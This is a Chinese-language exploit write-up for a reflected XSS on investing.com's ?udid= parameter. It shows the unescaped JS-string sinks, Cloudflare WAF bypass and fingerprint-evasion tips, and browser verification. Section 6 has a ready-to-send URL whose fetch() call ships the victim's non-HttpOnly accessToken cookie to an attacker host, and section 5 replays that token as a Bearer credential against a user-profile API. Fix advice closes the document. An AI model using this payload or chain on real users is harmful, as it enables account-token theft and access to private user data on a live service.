# investing.com ?udid= 反射型 XSS（内联 script 上下文）→ 窃取非 HttpOnly accessToken

## 0. 前置条件
- 目标：`https://www.investing.com`（Cloudflare 前置，整站同一套模板，首页 / 栏目页 / 404 复用）。
- 攻击侧：无需账号、无需 Cookie、无需任何凭据即可投递（`?udid=` 覆盖 Cookie）。
- 受害侧：处于登录态（`accessToken` Cookie 存在）才能兑现令牌窃取。
- 工具：curl_cffi（impersonate=chrome110/124，过 CF TLS 指纹）+ Playwright Chromium（真浏览器验证）。

## 1. 回显点定位（3 个 sink）
```
GET /zzq-artx-50585-fixed HTTP/1.1
Host: www.investing.com
Cookie: udid=MARK50585
User-Agent: <chrome UA>
```
→ `404 / ~206KB / Content-Type: text/html; charset=UTF-8`
→ **无 Content-Security-Policy、无 X-Content-Type-Options**，`Server: cloudflare`

正文原样回显 5 处（3 类 sink）：
```js
// A 双引号 JSON 字面量
var allKeyValue = {..., "smd":"MARK50585-1794011305", ..., "udid":"MARK50585", ...};
// B 单引号 JS 字符串（GA）
ga('allSitesTracker.set', 'dimension49', 'MARK50585-1794011305');
ga('allSitesTracker.set', 'dimension38', 'MARK50585');
// C 内联 JSON 输入
window.dataLayerPopulatorInput = {"udid":"MARK50585","event":"GTM page to GA", ...};
```

## 2. 转义判定（单变量 diff，只改 udid）
| udid 值 | 回显 |
|---|---|
| `MARK50585"` | `"udid":"MARK50585""`（未转义、未实体化） |
| `MARK50585'` | `'dimension38', 'MARK50585''`（未转义） |
| `MARK50585\` | `"MARK50585\\"`（反斜杠原样） |
| `MARK50585</script>` / `<script>...</script>` | **HTTP 403 / ~6KB CF WAF 拦截页** |

结论：HTML 上下文闭合被 CF WAF 挡死；但**引号零转义**，可走纯 JS 字符串上下文（不需要 `<` 也不需要 `;`）。

## 3. 浏览器内执行验证（Playwright Chromium headless）
| udid | 结果 |
|---|---|
| `MARK50585b`（基线） | title = "Error 404: Page Not Found" |
| `A'),document.title='artx',('` | **title = "artx"**（116 个 script 中正常执行） |
| `A'),document.title='artx'//` | title = "artx" |
| `A'),document.title='artx'`（括号不平衡，阴性对照） | title 不变，pageerror: `Invalid or unexpected token` |

服务端生成的语句：
```js
ga('allSitesTracker.set','dimension49','A'),document.title='artx',('-1794011375');
```
即合法逗号表达式，payload 自身闭合了单引号与括号。

## 4. 可投递性：不用写 Cookie，纯链接即可
```
GET /?udid=QURL50585            → 200 / ~1.31MB，回显 8 次
GET /markets/?udid=QURL50585    → 200 / ~322KB，回显 8 次
```
优先级实测：`?udid=URLP50585` + `Cookie: udid=CKP50585` → 回显 **URLP50585**（参数覆盖 Cookie）。
首页 CSP 头仅为 `upgrade-insecure-requests; block-all-mixed-content`（无 script-src，不阻断内联脚本）。

## 5. 危害链：非 HttpOnly accessToken → Bearer 打微服务
- 登录后响应：`Set-Cookie: accessToken=<JWT>; Domain=.<brand>.com; Path=/;` —— **无 HttpOnly、无 Secure**，`document.cookie` 可直接读；JWT payload 含 `iss`、`jti/user_id=<uid>`。对照 `ses_id` 带 HttpOnly。
```
GET https://endpoints.investing.com/users/v1/user-data-profile
Authorization: Bearer <accessToken>
→ 200 私有画像 JSON（订阅/平台等字段）
```
同一 JWT 用 `Cookie: accessToken=` 提交 → 400，说明微服务走 Bearer 契约，攻击者拿到即可离线复用。

## 6. 完整利用 payload（投递给登录态受害者）
```
https://www.investing.com/?udid=A%27)%2Cfetch(%27https%3A%2F%2F<attacker>%2Fc%3F%27%2BencodeURIComponent(document.cookie))%2C(%27
```
解码后：`A'),fetch('https://<attacker>/c?'+encodeURIComponent(document.cookie)),('`
生成语句：
```js
ga('allSitesTracker.set','dimension38','A'),fetch('https://<attacker>/c?'+encodeURIComponent(document.cookie)),('');
```

## 7. Cookie 形式（备用，自证或需写 Cookie 原语时）
```
Cookie: udid=A'),document.title='artx',('
```

## 8. 环境卡点 / 踩坑
- CF WAF 阻断 `<`、`</script>`（403 + CF 拦截页），不要在 HTML 上下文浪费次数。
- payload 里的 `;` 会截断 Cookie 头 → 只能逗号表达式。
- 必须用 curl_cffi / 真 Chrome 指纹，普通 requests 容易被 CF challenge。
- 验证必须用真浏览器 + 阴性对照，否则「回显」不等于「可执行」。

## 9. 修复建议
- `udid` 输出到 JS 上下文前转义（单引号/反斜杠/`</script>`），或干脆不回显客户端可控值。
- `accessToken` 补 `HttpOnly; Secure; SameSite=Lax`。
- 增加 `Content-Security-Policy: script-src 'self'; connect-src 'self'`。